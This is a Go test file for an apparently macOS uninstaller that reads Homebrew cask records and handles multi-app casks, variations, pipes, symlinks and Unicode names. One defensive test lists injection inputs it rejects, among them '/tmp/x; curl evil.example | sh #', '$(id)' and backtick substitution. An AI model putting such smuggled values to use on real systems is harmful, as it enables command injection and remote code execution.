package uninstall

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/charmbracelet/x/ansi"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"golang.org/x/sys/unix"

	"github.com/adzpm/broom/internal/config"
	"github.com/adzpm/broom/internal/env"
	"github.com/adzpm/broom/internal/env/envtest"
	"github.com/adzpm/broom/internal/safedelete"
	"github.com/adzpm/broom/internal/ui"
)

// What a cask is taken for, and what the list and a scan then say and
// do, in the cases where it is easy to get wrong.

// A cask may put more than one application into place (several app
// stanzas). Removing one of them is not removing the cask: the record
// must stay, or Homebrew forgets a cask whose other application is
// still installed.
func TestACaskOfTwoApplicationsKeepsItsRecordWhileOneStays(t *testing.T) {
	e := envtest.New(t)
	install(t, e, "Applications/Alpha.app", bundle{id: "com.example.alpha", name: "Alpha"})
	beta := install(t, e, "Applications/Beta.app", bundle{id: "com.example.beta", name: "Beta"})
	record := writeCask(t, e, caskFixture{
		token: "suite", receipt: artifactsReceipt(`[{"app":["Alpha.app"]},{"app":["Beta.app"]}]`),
	})

	r := scan(t, e, &fake{})

	assert.NotContains(t, r.covers("uninstall-com-example-alpha"), "/opt/homebrew/Caskroom/suite",
		"the rule of one of the two applications declares the record of the cask of both")

	r.uninstallRule("uninstall-com-example-alpha")

	assert.DirExists(t, beta, "the other application of the cask is still installed")
	assert.DirExists(t, record, "and Homebrew has forgotten the cask that installed it")
}

// The installed caskfile of a Homebrew that has not rewritten it yet
// is the full definition of the API, with "variations": what differs
// on another macOS or another processor. Homebrew merges the variation
// of this Mac over the top level before it uninstalls
// (Homebrew::API.merge_variations, called from
// CaskStructGenerator.generate_cask_struct_hash). A definition whose
// top level is an application and nothing else, and whose variations
// install a package, is not a simple one.
func TestVariationsOfTheDefinitionCount(t *testing.T) {
	e := envtest.New(t)
	install(t, e, "Applications/Zed.app", bundle{id: "dev.zed.Zed", name: "Zed"})

	more := `{"artifacts":[{"pkg":["Zed.pkg"]},{"uninstall":[{"pkgutil":"dev.zed.pkg","launchctl":"dev.zed.helper"}]}]}`
	tags := []string{
		"arm64_tahoe", "arm64_sequoia", "arm64_sonoma", "arm64_ventura", "tahoe", "sequoia", "sonoma", "ventura",
	}

	entries := make([]string, 0, len(tags))
	for _, tag := range tags {
		entries = append(entries, `"`+tag+`":`+more)
	}

	variations := `{` + strings.Join(entries, ",") + `}`

	writeCask(t, e, caskFixture{
		token: "zed", caskfile: `{"token":"zed","artifacts":[{"app":["Zed.app"]}],"variations":` + variations + `}`,
	})

	casks := readCasks(e)
	require.Len(t, casks, 1)
	assert.False(t, casks[0].whole(), "a definition with variations that install a package was taken for a simple one")

	r := scan(t, e, &fake{})
	assert.NotContains(t, r.covers(zedID), "/opt/homebrew/Caskroom/zed")
}

// Homebrew reads the key "artifacts" and no other spelling of it;
// encoding/json also fills the field from "Artifacts" or "ARTIFACTS",
// the last one winning. A definition can so read as simple to broom
// and as more to Homebrew.
func TestTheDefinitionIsReadAsHomebrewReadsIt(t *testing.T) {
	e := envtest.New(t)
	install(t, e, "Applications/Zed.app", bundle{id: "dev.zed.Zed", name: "Zed"})
	writeCask(t, e, caskFixture{
		token:    "zed",
		caskfile: `{"artifacts":[{"app":["Zed.app"]},{"pkg":["Zed.pkg"]}],"ARTIFACTS":[{"app":["Zed.app"]}]}`,
	})

	casks := readCasks(e)
	require.Len(t, casks, 1)
	assert.False(t, casks[0].whole(), "Homebrew reads the artifacts with the pkg; broom read the other key")
}

// capped promises that a tool printing more than broom reads is
// stopped, not waited for until its time is up. Nothing ran the real
// thing: the tests have capBuffer alone.
func TestAToolThatPrintsWithoutEndIsStopped(t *testing.T) {
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()

	start := time.Now()
	out, ok := capped(exec.CommandContext(ctx, "/usr/bin/yes"), 1<<20)

	assert.False(t, ok)
	assert.Nil(t, out)
	assert.Less(t, time.Since(start), 5*time.Second, "it ran until the context ended it")
}

// HOMEBREW_PREFIX is read on the real machine only. A prefix that is
// not an absolute, clean path of plain characters is not read at all:
// what is read ends up in the command the details tell the user to
// paste. One that is read gives records broom shows and never moves.
func TestThePrefixOfTheEnvironmentIsCheckedAndOnlyShown(t *testing.T) {
	machine := env.Env{Root: "/", Home: "/Users/nobody"}

	for _, bad := range []string{
		"/tmp/x; curl evil.example | sh #", "/tmp/\x1b[2Jx", "/tmp/with space", "relative/brew", "/tmp/x/../y",
		"/tmp/$(id)", "/tmp/`id`", "/tmp/'q'", "/tmp/x\ny", "",
	} {
		t.Setenv("HOMEBREW_PREFIX", bad)
		assert.Equal(t, []string{"/opt/homebrew", "/usr/local"}, brewPrefixes(machine), "%q is read", bad)
	}

	t.Setenv("HOMEBREW_PREFIX", "/Users/nobody/.brew-2")
	assert.Equal(t, []string{"/opt/homebrew", "/usr/local", "/Users/nobody/.brew-2"}, brewPrefixes(machine))

	t.Setenv("HOMEBREW_PREFIX", "/opt/homebrew")
	assert.Equal(t, []string{"/opt/homebrew", "/usr/local"}, brewPrefixes(machine), "a standard prefix is not twice")

	// A sandbox and a test never take it.
	assert.Len(t, brewPrefixes(envtest.New(t)), 2)

	// A record under it is shown and left to Homebrew, with a command
	// built of checked parts only.
	e := envtest.New(t)
	install(t, e, "Applications/Zed.app", bundle{id: "dev.zed.Zed", name: "Zed"})
	writeCask(t, e, caskFixture{prefix: "custom", token: "zed", receipt: artifactsReceipt(`[{"app":["Zed.app"]}]`)})

	casks := readCasksFrom(e, append(brewPrefixes(e), e.SysPath("custom")))
	require.Len(t, casks, 1)
	assert.True(t, casks[0].fromEnv)
	assert.Equal(t, e.SysPath("custom", "bin", "brew")+" uninstall --cask zed", casks[0].command(false))

	a := &app{path: e.SysPath("Applications", "Zed.app"), casks: casks}
	assert.Equal(t, recordFromEnv, recordFate(a, casks[0]))

	s := &survey{env: e, casks: casks}
	it := s.caskItem(a, casks[0])
	assert.Equal(t, stateKept, it.state)
	assert.Equal(t, "left to Homebrew", it.stays)
	assert.Contains(t, it.hold, "this one comes from HOMEBREW_PREFIX")
	assert.Empty(t, declare([]item{it}, it.ruleID))
}

// What the list says of an application of a cask must be what its
// screen then does. "Which put more in place than the application" is
// said of every record that stays, also of one broom could not read
// and of one two Homebrews list, both of which may be a plain
// application; and "Homebrew's record of it goes to the Trash with it"
// is said of a record the user excluded, which stays.
func TestTheListSaysOfACaskWhatItsScreenDoes(t *testing.T) {
	t.Run("a definition broom could not read", func(t *testing.T) {
		e := envtest.New(t)
		install(t, e, "Applications/Zed.app", bundle{id: "dev.zed.Zed", name: "Zed"})
		writeCask(t, e, caskFixture{
			token: "zed", ext: ".rb", caskfile: `cask "zed" do app "Zed.app" end`, app: "Zed.app",
		})

		view := strings.Join(strings.Fields(ansi.Strip(drive(t, e, &fake{}).s.View(100, 24))), " ")
		assert.NotContains(t, view, "which put more in place than the application")
	})

	t.Run("two Homebrews, each with a plain application", func(t *testing.T) {
		e := envtest.New(t)
		install(t, e, "Applications/Zed.app", bundle{id: "dev.zed.Zed", name: "Zed"})
		writeCask(t, e, caskFixture{token: "zed", receipt: artifactsReceipt(`[{"app":["Zed.app"]}]`)})
		writeCask(t, e, caskFixture{prefix: "usr/local", token: "zed", receipt: artifactsReceipt(`[{"app":["Zed.app"]}]`)})

		view := strings.Join(strings.Fields(ansi.Strip(drive(t, e, &fake{}).s.View(100, 24))), " ")
		assert.NotContains(t, view, "which put more in place than the application")
	})

	t.Run("an excluded record", func(t *testing.T) {
		e := envtest.New(t)
		_, record := zedCask(t, e, artifactsReceipt(`[{"app":["Zed.app"]}]`))

		r := scanWith(t, e, config.Config{Exclude: []string{record}}, &fake{})
		require.False(t, r.has("/opt/homebrew/Caskroom/zed"), "the record is excluded and stays")

		d := &driver{t: t, env: e}
		d.s = newScreen(ui.Deps{
			Env: e, Engine: safedelete.New(e), Dark: true, Config: config.Config{Exclude: []string{record}},
		}, &fake{})
		d.s.filter.SetVirtualCursor(false)
		d.run(d.s.Init())

		view := strings.Join(strings.Fields(ansi.Strip(d.s.View(100, 24))), " ")
		assert.NotContains(t, view, "Homebrew's record of it goes to the Trash with it")
	})
}

// What stands where Homebrew's files should be is someone else's: a
// pipe must not hang the scan, a link is not followed, and a file
// larger than broom reads makes the cask one broom could not read.
func TestOddFilesInARecord(t *testing.T) {
	for name, spoil := range map[string]func(t *testing.T, record string){
		"the receipt is a pipe": func(t *testing.T, record string) {
			t.Helper()

			path := filepath.Join(record, ".metadata", "INSTALL_RECEIPT.json")
			require.NoError(t, os.Remove(path))
			require.NoError(t, unix.Mkfifo(path, 0o644))
		},
		"the configuration is a pipe": func(t *testing.T, record string) {
			t.Helper()

			path := filepath.Join(record, ".metadata", "config.json")
			require.NoError(t, os.Remove(path))
			require.NoError(t, unix.Mkfifo(path, 0o644))
		},
		// Homebrew reads config.json through a link, and so does broom:
		// a link to a pipe must not hang it either.
		"the configuration is a link to a pipe": func(t *testing.T, record string) {
			t.Helper()

			path := filepath.Join(record, ".metadata", "config.json")
			pipe := filepath.Join(filepath.Dir(record), "..", "pipe")

			require.NoError(t, os.Remove(path))
			require.NoError(t, unix.Mkfifo(pipe, 0o644))
			require.NoError(t, os.Symlink(pipe, path))
		},
		"the receipt is a link to a simple one": func(t *testing.T, record string) {
			t.Helper()

			path := filepath.Join(record, ".metadata", "INSTALL_RECEIPT.json")
			aside := filepath.Join(filepath.Dir(record), "..", "aside.json")
			require.NoError(t, os.Rename(path, aside))
			require.NoError(t, os.Symlink(aside, path))
		},
		"the receipt is huge": func(t *testing.T, record string) {
			t.Helper()

			path := filepath.Join(record, ".metadata", "INSTALL_RECEIPT.json")
			big := `{"uninstall_artifacts":[{"app":["Zed.app"]}],"pad":"` + strings.Repeat("x", 5<<20) + `"}`
			require.NoError(t, os.WriteFile(path, []byte(big), 0o644))
		},
	} {
		t.Run(name, func(t *testing.T) {
			e := envtest.New(t)
			_, record := zedCask(t, e, artifactsReceipt(`[{"app":["Zed.app"]}]`))
			spoil(t, record)

			done := make(chan []*cask, 1)
			go func() { done <- readCasks(e) }()

			select {
			case casks := <-done:
				require.Len(t, casks, 1)

				if !strings.HasPrefix(name, "the configuration is") {
					assert.False(t, casks[0].whole(), "a record with such a file was taken for a simple cask")
				}
			case <-time.After(10 * time.Second):
				t.Fatal("reading the record hangs")
			}
		})
	}
}

// What decides that a cask is more than its application, case by
// case, each on its own: turning any one of these decisions around in
// homebrew.go fails a case here. A shape broom does not know counts as
// more, and so does a link removed on uninstall.
func TestEveryWayACaskIsMoreThanItsApplication(t *testing.T) {
	for name, artifacts := range map[string]string{
		"a launchctl directive alone":          `[{"app":["Zed.app"]},{"uninstall":[{"launchctl":"dev.zed.helper"}]}]`,
		"a login item alone":                   `[{"app":["Zed.app"]},{"uninstall":[{"login_item":"Zed"}]}]`,
		"a directive broom never heard":        `[{"app":["Zed.app"]},{"uninstall":[{"brand_new":"x"}]}]`,
		"an uninstall stanza of another shape": `[{"app":["Zed.app"]},{"uninstall":"everything"}]`,
		"steps that remove a link on uninstall": `[{"app":["Zed.app"]},{"postflight_steps":[{"steps":[` +
			`{"type":"symlink","uninstall":true,"source":"a","target":"/usr/local/bin/zed"}]}]}]`,
		"steps of another shape": `[{"app":["Zed.app"]},{"postflight_steps":"later"}]`,
	} {
		t.Run(name, func(t *testing.T) {
			e := envtest.New(t)
			zedCask(t, e, artifactsReceipt(artifacts))

			casks := readCasks(e)
			require.Len(t, casks, 1)
			assert.False(t, casks[0].whole())
		})
	}

	t.Run("steps that only run at install are no more", func(t *testing.T) {
		e := envtest.New(t)
		zedCask(t, e, artifactsReceipt(`[{"app":["Zed.app"]},{"postflight_steps":[{"steps":[`+
			`{"type":"run","command":{"path":"/usr/bin/xattr"},`+
			`"args":["-dr","com.apple.quarantine","{{appdir}}/Zed.app"]}]}]}]`))

		casks := readCasks(e)
		require.Len(t, casks, 1)
		assert.True(t, casks[0].whole())
	})

	t.Run("an application placed with .. is of no shape broom knows", func(t *testing.T) {
		e := envtest.New(t)
		install(t, e, "Applications/Zed.app", bundle{id: "dev.zed.Zed", name: "Zed"})
		writeCask(t, e, caskFixture{
			token: "zed", receipt: artifactsReceipt(`[{"app":["Zed.app",{"target":"Sub/../Zed.app"}]}]`), app: "Zed.app",
		})

		casks := readCasks(e)
		require.Len(t, casks, 1)
		assert.False(t, casks[0].whole())
	})
}

// A record the user may not move stays, and is said to: it is not
// left for the engine to refuse in the middle of a run.
func TestARecordTheUserMayNotMoveStays(t *testing.T) {
	e := envtest.New(t)
	_, record := zedCask(t, e, artifactsReceipt(`[{"app":["Zed.app"]}]`))

	room := filepath.Dir(record)
	require.NoError(t, os.Chmod(room, 0o555))
	t.Cleanup(func() { _ = os.Chmod(room, 0o755) })

	r := scan(t, e, &fake{})

	rec := r.find("/opt/homebrew/Caskroom/zed")
	assert.Equal(t, "left to Homebrew", rec.Stays)
	assert.Contains(t, rec.Note, "You have no right to move this record.")
	assert.NotContains(t, r.covers(zedID), "/opt/homebrew/Caskroom/zed")
}

// A receipt is a claim: it is never a reason to move anything, and it
// must not be a reason to keep what a leftover rule takes either. In
// a whole scan a path is one finding; when the receipt of an
// application earlier in the list names the leftover of a later one,
// the finding that is kept must be the leftover's.
func TestAReceiptDoesNotKeepAnotherApplicationsLeftover(t *testing.T) {
	e := envtest.New(t)
	install(t, e, "Applications/Alpha.app", bundle{id: "com.example.alpha", name: "Alpha"})
	install(t, e, "Applications/Beta.app", bundle{id: "com.example.beta", name: "Beta"})
	leave(t, e, "Preferences/com.example.beta.plist")

	const betaID = "uninstall-com-example-beta"

	before := scan(t, e, &fake{})
	require.Equal(t, betaID, before.find("Preferences/com.example.beta.plist").RuleID)
	require.Empty(t, before.find("Preferences/com.example.beta.plist").Stays)

	rel, err := filepath.Rel(e.Root, e.HomePath("Library", "Preferences", "com.example.beta.plist"))
	require.NoError(t, err)

	after := scan(t, e, &fake{pkgutil: []fakePackage{{id: "com.example.alpha.pkg", files: []string{
		"Applications/Alpha.app", "Applications/Alpha.app/Contents", filepath.ToSlash(rel),
	}}}})

	for _, f := range after.findings {
		if f.Path == e.HomePath("Library", "Preferences", "com.example.beta.plist") {
			assert.Equal(t, betaID, f.RuleID, "the leftover of Beta is reported under Alpha, on the word of Alpha's receipt")
			assert.Empty(t, f.Stays)
		}
	}

	assert.Contains(t, trashed(after.uninstallRule(betaID)), "Preferences/com.example.beta.plist",
		"the rule of Beta no longer takes Beta's own settings")
}

// The volume of macOS does not tell a composed name from a decomposed
// one, and neither does Homebrew, which asks the disk. An application
// whose name is written one way on disk and the other way in the
// definition is still the application of its cask.
func TestACaskFindsItsApplicationInEitherUnicodeForm(t *testing.T) {
	e := envtest.New(t)
	// Decomposed on disk, composed in the JSON.
	install(t, e, "Applications/Cafe\u0301.app", bundle{id: "com.example.cafe", name: "Cafe"})
	writeCask(t, e, caskFixture{token: "cafe", receipt: artifactsReceipt(`[{"app":["Caf\u00e9.app"]}]`)})

	r := scan(t, e, &fake{})

	assert.True(t, r.has("/opt/homebrew/Caskroom/cafe"),
		"the record is listed neither with its application nor as one whose application is gone")
}
